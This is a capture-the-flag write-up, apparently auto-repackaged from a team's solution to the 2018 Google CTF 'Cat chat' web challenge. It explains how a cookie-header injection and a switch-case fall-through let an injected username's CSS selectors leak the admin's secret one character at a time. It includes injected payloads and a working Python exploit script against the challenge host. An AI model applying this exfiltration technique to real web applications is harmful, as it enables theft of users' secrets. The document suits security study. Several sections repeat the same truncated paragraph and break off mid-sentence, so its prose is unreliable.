# Cat chat (web 210p, 46 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6D3752A0AF7C13CE`
> Repository: p4-team/ctf
> Original path: 2018-06-23-google-ctf/web_catchat/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-06-23-google-ctf/web_catchat/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2018 06 23 Google CTF
**Difficulty:** 

## Description

the first important part is the location of the flag, visible in the source code of the server code for handling /secret command: If someone issues this command, then server sends a cookie flag with a designated value. From the description of the command we can guess that admin already has this cookie set, so our goal is to steal the cookie. We notice here that there is a injection that allows us to add more parameters to the cookie header, so theoretically we could set secret with value ; Path=/whatever; and thus overwrite the original intended cookie Path parameter. This is useful, because it means we could use /secret something; domain=gooe.com to avoid setting a new cookie, so we won't o

## Concept

the first important part is the location of the flag, visible in the source code of the server code for handling /secret command: If someone issues this command, then server sends a cookie flag with a designated value. From the description of the command we can guess that admin already has this cookie set, so our goal is to steal the cookie. We notice here that there is a injection that allows us to add more parameters to the cookie header, so theoretically we could set secret with value ; Path=/whatever; and thus overwrite the original intended cookie Path parameter. This is useful, because it means we could use /secret something; domain=gooe.com to avoid setting a new cookie, so we won't o

## Objective

Reproduce the documented solution for Cat chat (web 210p, 46 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- From the sources
- XSS
- XSS (command 2)
- XSS (command 3)

## Tools

python

## Phases

### exploitation: From the sources

the first important part is the location of the flag, visible in the source code of the server code for handling /secret command: If someone issues this command, then server sends a cookie flag with a designated value. From the description of the command we can guess that admin already has this cookie set, so our goal is to steal the cookie. We notice here that there is a injection that allows us to add more parameters to the cookie header, so theoretically we could set secret with value ; Path=

```javascript
case '/secret':
        if (!(arg = msg.match(/\/secret (.+)/))) break;
        res.setHeader('Set-Cookie', 'flag=' + arg[1] + '; Path=/; Max-Age=31536000');
        response = {type: 'secret'};
```

### analysis: XSS

Stealing cookie would seem like a classic XSS task, however if we check the Content Security Policy header we can see that the whole application has: So there is no way we can run any javascript there without a reflected xss somewhere on the website. However, we can notice that there is a chance to load a inline CSS. But once we analyse the client code, we notice that the cookie is not the only place where the flag might be present. In the client-side handler for server messages we can see: So i

```text
default-src 'self'; 
style-src 'unsafe-inline' 'self'; 
script-src 'self' https://www.google.com/recaptcha/ https://www.gstatic.com/recaptcha/; 
frame-src 'self' https://www.google.com/recaptcha/
```

**Expected:** show a span with flag in it.

### analysis: XSS (command 2)

Stealing cookie would seem like a classic XSS task, however if we check the Content Security Policy header we can see that the whole application has: So there is no way we can run any javascript there without a reflected xss somewhere on the website. However, we can notice that there is a chance to load a inline CSS. But once we analyse the client code, we notice that the cookie is not the only place where the flag might be present. In the client-side handler for server messages we can see: So i

```javascript
secret(data) { display(`Successfully changed secret to *****`); },
```

**Expected:** show a span with flag in it.

### analysis: XSS (command 3)

Stealing cookie would seem like a classic XSS task, however if we check the Content Security Policy header we can see that the whole application has: So there is no way we can run any javascript there without a reflected xss somewhere on the website. However, we can notice that there is a chance to load a inline CSS. But once we analyse the client code, we notice that the cookie is not the only place where the flag might be present. In the client-side handler for server messages we can see: So i

Documented artifact:
span[data-secret^={letter} i]{{background: url({some_url}?msg={letter})}}

**Expected:** show a span with flag in it.

### exploitation: Solution to the first problem can be found in the code handling banned users:

If we look closely at the else case, we can notice that DOM of the page will get extended with span[data-name^=${esc(data.name)}] { color: red; }, and we control the data.name parameter, since it's the username of banned user. We can, therefore, use a name which closes the opening style tags and adds new ones, for example: This way we can inject exfiltration CSS code, which will get triggered if any of users present on the chat have the secret displayed on the screen and it starts with C. The on

```javascript
ban(data) {
      if (data.name == localStorage.name) {
        document.cookie = 'banned=1; Path=/';
        sse.close();
        display(`You have been banned and from now on won't be able to receive and send messages.`);
      } else {
        display(`${esc(data.name)} was banned.span[data-name^=${esc(data.name)}] { color: red; }`);
      }
    }
```

### exploitation: Solution to the first problem can be found in the code handling banned users: (command 2)

If we look closely at the else case, we can notice that DOM of the page will get extended with span[data-name^=${esc(data.name)}] { color: red; }, and we control the data.name parameter, since it's the username of banned user. We can, therefore, use a name which closes the opening style tags and adds new ones, for example: This way we can inject exfiltration CSS code, which will get triggered if any of users present on the chat have the secret displayed on the screen and it starts with C. The on

```bash
/name a i]{}] span[data-secret^=C i]{{background: url(/room/{room_id}/send?name=leaker&msg=C)}}span[data-name^=whatever
```

### analysis: convince admin to issue `/secret` command

Now we come to the last issue, how to convince admin to issue /secret command. This is a bit funny, because we've seen in writeups of some other teams, that they got this part all wrong, and their solution worked purely by accident. We've spent quite a while on this step, because we knew from the start that simply forcing admin to send message /secret something to the chat won't work, contrary to what some other teams claim. We tested this on a standard user, and we confirmed in the source code

```javascript
case '/secret':
        if (!(arg = msg.match(/\/secret (.+)/))) break;
        res.setHeader('Set-Cookie', 'flag=' + arg[1] + '; Path=/; Max-Age=31536000');
        response = {type: 'secret'};
```

### analysis: So how come it actually worked for some other teams?

Pure coincidence. The real vulnerability is in the event handling function on the server side: We have a long switch-case block here, but there is no break anywhere! Handling a single action does not stop the execution flow, it just falls through. This means if packet /name xx /ban yy /secret zz comes to the server, all of those commands will get executed! If we now check how the ban command is issued by admin on the client side: We can see that we can easily set a special name which contains /s

```javascript
switch (msg.match(/^\/[^ ]*/)[0]) {
      case '/name':
        if (!(arg = msg.match(/\/name (.+)/))) break;
        response = {type: 'rename', name: arg[1]};
        broadcast(room, {type: 'name', name: arg[1], old: name});
      case '/ban':
        if (!(arg = msg.match(/\/ban (.+)/))) break;
        if (!req.admin) break;
        broadcast(room, {type: 'ban', name: arg[1]});
      case '/secret':
        if (!(arg = msg.match(/\/secret (.+)/))) break;
        res.setHeader('Set-Cookie', 'flag=' + arg[1] + '; Path=/; Max-Age=31536000');
        response = {type: 'secret'};
      case '/report':
        if (!(arg = msg.match(/\/report (.+)/))) break;
        var ip = req.headers['x-forwarded-for'];
        ip = ip ? ip.split(',')[0] : req.connection.remoteAddress;
        response = await admin.report(arg[1], ip, `https://${req.headers.host}/room/${room}/`);
    }
```

### analysis: So how come it actually worked for some other teams? (command 2)

Pure coincidence. The real vulnerability is in the event handling function on the server side: We have a long switch-case block here, but there is no break anywhere! Handling a single action does not stop the execution flow, it just falls through. This means if packet /name xx /ban yy /secret zz comes to the server, all of those commands will get executed! If we now check how the ban command is issued by admin on the client side: We can see that we can easily set a special name which contains /s

```javascript
send(`/ban ${name}`);
```

### exploitation: Our attack approach at this point is quite clear:

1. Create a user named /secret something; domain=gooe.com 2. Create a user with CSS exfiltration name. 3. Place one more user on the channel, to listen for flag characters. 4. Call admin via /report 5. Send dog message from the first user, get him banned and force admin to issue /secret command 6. Send dog message from the second user, get him banned and force admin to leak first character of the flag We can then repeat those steps for 2nd, 3rd and next flag characters. We've made a semi-automat

```python
import time

from requests import get
from requests import session

FLAG_CHARSET = '0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!"#$%&()*+,-./:;?@[\\]^_|~ '
CSS_HACK = """span[data-secret^={letter} i]{{background: url(/room/{room_id}/send?name=admin&msg={letter})}}"""
ROOM_ID = 'fe1fc600-c41b-454f-85eb-e5f03da8b435'
URL = 'https://cat-chat.web.ctfcompetition.com/room/{room_id}/'.format(room_id=ROOM_ID)

def send_message(session, name, message):
    return session.get(URL + 'send', params={'name': name, 'msg': message}, headers={'Referer': URL})

def change_name(session, new_name):
    return send_message(session, 'python_bot', "/name %s" % new_name)

def main():
    flag_payload = '/name a i]{}]'
    flag_payload += ''.join([CSS_HACK.format(room_id=ROOM_ID, letter=x) for x in FLAG_CHARSET])
    flag_payload += 'span[data-name^=whatever'
    captcha = raw_input('captcha code:')
    r = get(URL + 'send', params={'name': 'bzorp', 'msg': '/report %s' % captcha}, headers={'Referer': URL})
    time.sleep(1)
    cookier = session()
    cookier.get(URL)
    change_name(cookier, '/secret something; domain=gooe.com')
    send_message(cookier, '/secret something; domain=gooe.com', 'dog')
    time.sleep(2)
    flag_stealer = session()
    flag_stealer.get(URL)
    send_message(flag_stealer, flag_payload, 'dog')

main()
```

## Source

- Repository: `p4-team/ctf`
- Path: `2018-06-23-google-ctf/web_catchat/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-06-23-google-ctf/web_catchat/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
